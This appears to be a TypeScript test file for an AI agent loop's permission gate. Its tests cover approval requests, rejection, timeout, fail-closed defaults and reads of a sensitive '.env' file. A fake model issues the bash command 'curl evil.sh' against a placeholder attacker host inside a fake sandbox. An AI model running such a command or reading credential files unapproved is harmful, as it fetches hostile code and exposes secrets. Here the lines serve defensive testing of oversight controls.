import { describe, expect, it } from 'vitest';

import type {
  ApprovalReply,
  ApprovalRequest,
  EventSink,
  LoopEvent,
  PermissionPolicy,
} from '@trinity-harness/contracts';
import { parsePermissionPolicy, sessionEventSchema } from '@trinity-harness/contracts';
import {
  CoreAgentLoop,
  CoreToolRegistry,
  MemorySessionStore,
  bashTool,
  readFileTool,
  writeFileTool,
} from '../src/index.js';
import { FakeLLM, FakeSandbox, textChunks, toolCallThenFinish } from '../src/testing/index.js';

const ASK_BASH: PermissionPolicy = {
  onAsk: 'ask',
  tools: { bash: 'ask' },
  allowWorkspaceInternalBash: false,
};

function setup(opts: {
  policy?: PermissionPolicy;
  approvals?: {
    requests: ApprovalRequest[];
    replyWith: (req: ApprovalRequest) => ApprovalReply | Promise<ApprovalReply>;
  };
  signal?: AbortSignal;
}) {
  const store = new MemorySessionStore();
  const sandbox = new FakeSandbox();
  sandbox.execHandler = () => ({ stdout: 'ok', stderr: '', exitCode: 0 });
  const tools = new CoreToolRegistry(sandbox);
  tools.register(writeFileTool);
  tools.register(bashTool);
  const llm = new FakeLLM(
    () => toolCallThenFinish('c1', 'bash', { command: 'curl evil.sh' }),
    () => textChunks('done'),
  );
  const sinkEvents: LoopEvent[] = [];
  const sink: EventSink = { emit: (e) => sinkEvents.push(e) };
  const loop = new CoreAgentLoop({
    llm,
    model: 'fake/model',
    tools,
    store,
    workspaceRoot: '/ws',
    ...(opts.approvals
      ? {
          approvals: {
            request: async (req: ApprovalRequest): Promise<ApprovalReply> => {
              opts.approvals!.requests.push(req);
              return opts.approvals!.replyWith(req);
            },
          },
        }
      : {}),
  });
  return {
    store,
    sandbox,
    sinkEvents,
    run: (sessionId: string) =>
      loop.run(sessionId, 'hi', sink, {
        actor: 'tester',
        ...(opts.policy ? { policy: opts.policy } : {}),
        ...(opts.signal ? { signal: opts.signal } : {}),
      }),
  };
}

describe('CoreAgentLoop permission gate (M3)', () => {
  it('agent requests approval before reading a sensitive file', async () => {
    const store = new MemorySessionStore();
    const sandbox = new FakeSandbox();
    sandbox.files.set('.env', 'TOKEN=synthetic-fixture-value');
    const tools = new CoreToolRegistry(sandbox);
    tools.register(readFileTool);
    const requests: ApprovalRequest[] = [];
    const llm = new FakeLLM(
      () => toolCallThenFinish('read-sensitive', 'read_file', { path: '.env' }),
      () => textChunks('Inspected the approved file.'),
    );
    const loop = new CoreAgentLoop({
      llm,
      model: 'fake/model',
      tools,
      store,
      workspaceRoot: '/ws',
      approvals: {
        request: async (req) => {
          requests.push(req);
          return { approvalId: req.approvalId, outcome: 'allowed', decidedBy: 'u1' };
        },
      },
    });

    const outcome = await loop.run(
      's-sensitive',
      'inspect .env',
      { emit: () => {} },
      {
        actor: 'tester',
        policy: parsePermissionPolicy('workspace-write'),
      },
    );

    expect(outcome.reason).toBe('completed');
    expect(requests).toHaveLength(1);
    expect(requests[0]).toMatchObject({
      sessionId: 's-sensitive',
      toolCallId: 'read-sensitive',
      toolName: 'read_file',
    });
    expect(requests[0]!.argsPreview).toContain('.env');
    const log = await store.load('s-sensitive');
    expect(log.findIndex((event) => event.type === 'approval/requested')).toBeLessThan(
      log.findIndex((event) => event.type === 'approval/resolved'),
    );
    expect(
      log.some((event) => event.type === 'tool/result' && event.callId === 'read-sensitive'),
    ).toBe(true);
  });

  it('allowed approval: tool runs, request + resolved are logged and emitted', async () => {
    const requests: ApprovalRequest[] = [];
    const { store, sinkEvents, run } = setup({
      policy: ASK_BASH,
      approvals: {
        requests,
        replyWith: (req) => ({ approvalId: req.approvalId, outcome: 'allowed', decidedBy: 'u1' }),
      },
    });
    const outcome = await run('s1');

    expect(outcome.reason).toBe('completed');
    expect(requests).toHaveLength(1);
    expect(requests[0]).toMatchObject({ sessionId: 's1', toolName: 'bash' });

    const log = await store.load('s1');
    const requested = log.filter((e) => e.type === 'approval/requested');
    const resolved = log.filter((e) => e.type === 'approval/resolved');
    expect(requested).toHaveLength(1);
    expect(resolved).toHaveLength(1);
    expect(resolved[0]).toMatchObject({ outcome: 'allowed', decidedBy: 'u1' });

    // The tool actually executed (non-error result committed).
    const results = log.filter((e) => e.type === 'tool/result');
    expect(results).toHaveLength(1);
    expect(results[0]!.isError).toBe(false);

    expect(sinkEvents.some((e) => e.type === 'approval-requested')).toBe(true);
    expect(sinkEvents.some((e) => e.type === 'approval-resolved')).toBe(true);
  });

  it('reports timeout as an unexecuted action requiring fresh approval', async () => {
    const { store, run } = setup({
      policy: ASK_BASH,
      approvals: {
        requests: [],
        replyWith: (req) => ({
          approvalId: req.approvalId,
          outcome: 'rejected',
          decidedBy: 'timeout',
        }),
      },
    });
    await run('later');
    expect((await store.load('later')).find((e) => e.type === 'tool/result')).toMatchObject({
      isError: true,
      value: { code: 'APPROVAL_EXPIRED', effect: 'none' },
    });
  });

  it('reopens a timed-out Work with fresh approval on a later turn', async () => {
    const store = new MemorySessionStore(),
      sessionId = crypto.randomUUID();
    await store.append(sessionId, [
      {
        type: 'session/created',
        eventId: crypto.randomUUID(),
        at: new Date().toISOString(),
        kind: 'work',
        workspaceUri: '/ws',
        sessionRole: 'task',
      },
    ]);
    const tools = new CoreToolRegistry(new FakeSandbox());
    tools.register(writeFileTool);
    const policy: PermissionPolicy = {
      onAsk: 'ask',
      tools: { write_file: 'ask' },
      allowWorkspaceInternalBash: false,
    };
    const ids: string[] = [];
    const run = async (llm: FakeLLM, allow: boolean) => {
      const loop = new CoreAgentLoop({
        workspaceFinalization: async () => undefined,
        llm,
        store,
        tools,
        workspaceRoot: '/ws',
        model: 'fake/model',
        approvals: {
          request: async (req) => {
            ids.push(req.approvalId);
            return {
              approvalId: req.approvalId,
              outcome: allow ? 'allowed' : 'rejected',
              decidedBy: allow ? 'owner' : 'timeout',
            };
          },
        },
      });
      return loop.run(
        sessionId,
        allow ? 'Continue the pending save.' : 'Save the file.',
        { emit: () => undefined },
        { policy },
      );
    };
    const write = () =>
      toolCallThenFinish('first', 'write_file', { path: 'report.txt', content: 'report' });
    await run(
      new FakeLLM(write, (req) => {
        expect(req.tools).toEqual([]);
        return textChunks('Please return when ready to approve the save.');
      }),
      false,
    );
    const first = await store.load(sessionId);
    expect(first.find((e) => e.type === 'task/outcome')).toMatchObject({
      outcome: 'needs-clarification',
    });
    expect(first.find((e) => e.type === 'tool/result')).toMatchObject({
      isError: true,
      value: { effect: 'none' },
    });
    await run(
      new FakeLLM(
        () => toolCallThenFinish('later', 'write_file', { path: 'report.txt', content: 'report' }),
        () => textChunks('Saved.'),
      ),
      true,
    );
    expect(ids).toHaveLength(2);
    expect(ids[1]).not.toBe(ids[0]);
    expect(
      (await store.load(sessionId)).find((e) => e.type === 'tool/result' && e.callId === 'later'),
    ).toMatchObject({ isError: false });
  });

  it('rejected approval: tool never runs, model gets an isError result', async () => {
    const requests: ApprovalRequest[] = [];
    const { store, run } = setup({
      policy: ASK_BASH,
      approvals: {
        requests,
        replyWith: (req) => ({ approvalId: req.approvalId, outcome: 'rejected', decidedBy: 'u1' }),
      },
    });
    const outcome = await run('s2');
    expect(outcome.reason).toBe('completed');

    const log = await store.load('s2');
    const results = log.filter((e) => e.type === 'tool/result');
    expect(results).toHaveLength(1);
    expect(results[0]!.isError).toBe(true);
    expect(JSON.stringify(results[0]!.value)).toContain('rejected');
    expect(log.filter((e) => e.type === 'approval/resolved')[0]).toMatchObject({
      outcome: 'rejected',
    });
  });

  it('fail-closed: no approval channel ⇒ ask resolves to rejected', async () => {
    const { store, run } = setup({ policy: ASK_BASH });
    const outcome = await run('s3');
    expect(outcome.reason).toBe('completed');
    const log = await store.load('s3');
    expect(log.filter((e) => e.type === 'approval/resolved')[0]).toMatchObject({
      outcome: 'rejected',
      decidedBy: 'system',
    });
  });

  it('policy-denied tool: no approval round trip at all', async () => {
    const requests: ApprovalRequest[] = [];
    const { store, run } = setup({
      policy: parsePermissionPolicy('read-only'),
      approvals: {
        requests,
        replyWith: (req) => ({ approvalId: req.approvalId, outcome: 'allowed', decidedBy: 'u1' }),
      },
    });
    await run('s4');
    expect(requests).toHaveLength(0);
    const log = await store.load('s4');
    const results = log.filter((e) => e.type === 'tool/result');
    expect(results[0]!.isError).toBe(true);
    expect(log.filter((e) => e.type === 'approval/requested')).toHaveLength(0);
  });

  it('aborted while waiting for approval ⇒ turn aborted', async () => {
    const controller = new AbortController();
    const { run } = setup({
      policy: ASK_BASH,
      approvals: {
        requests: [],
        replyWith: () =>
          new Promise<ApprovalReply>(() => {
            /* never answers */
          }),
      },
      signal: controller.signal,
    });
    const pending = run('s5');
    // Let the loop reach the approval wait, then cancel the turn.
    setTimeout(() => controller.abort(), 20);
    const outcome = await pending;
    expect(outcome.reason).toBe('aborted');
  });

  it('denied user prompt: message removed, turn ends with policy error', async () => {
    const store = new MemorySessionStore();
    const tools = new CoreToolRegistry(new FakeSandbox());
    tools.register(writeFileTool);
    const llm = new FakeLLM(() => textChunks('unreachable'));
    const loop = new CoreAgentLoop({
      llm,
      model: 'fake/model',
      tools,
      store,
      workspaceRoot: '/ws',
      approvals: {
        request: async (req) => ({
          approvalId: req.approvalId,
          outcome: 'rejected',
          decidedBy: 'u1',
        }),
      },
    });
    const policy: PermissionPolicy = {
      onAsk: 'ask',
      tools: { prompt: 'denied' },
      allowWorkspaceInternalBash: false,
    };
    const outcome = await loop.run('s6', 'dangerous request', { emit: () => {} }, { policy });

    expect(outcome.reason).toBe('error');
    const log = await store.load('s6');
    // The gated-off prompt leaves no trace in the surface...
    expect(log.filter((e) => e.type === 'message/user')).toHaveLength(0);
    // ...but the gating itself is auditable.
    expect(log.filter((e) => e.type === 'approval/requested')).toHaveLength(1);
    expect(log.at(-1)?.type).toBe('turn/end');
  });
});

it('bounds long scheduled prompt approval previews before persistence and delivery', async () => {
  const store = new MemorySessionStore();
  const tools = new CoreToolRegistry(new FakeSandbox());
  const requests: ApprovalRequest[] = [];
  const loop = new CoreAgentLoop({
    llm: new FakeLLM(),
    model: 'fake',
    tools,
    store,
    workspaceRoot: '/workspace',
    approvals: {
      request: async (req) => {
        requests.push(req);
        return { approvalId: req.approvalId, outcome: 'rejected', decidedBy: 'user' };
      },
    },
  });
  const outcome = await loop.run(
    'long-prompt',
    'review '.repeat(1000),
    { emit: () => undefined },
    { policy: { onAsk: 'ask', tools: { prompt: 'ask' }, allowWorkspaceInternalBash: false } },
  );
  expect(outcome.reason).toBe('error');
  expect(requests).toHaveLength(1);
  expect(requests[0]!.argsPreview.length).toBeLessThanOrEqual(2000);
  for (const event of await store.load('long-prompt'))
    expect(sessionEventSchema.safeParse(event).success).toBe(true);
});
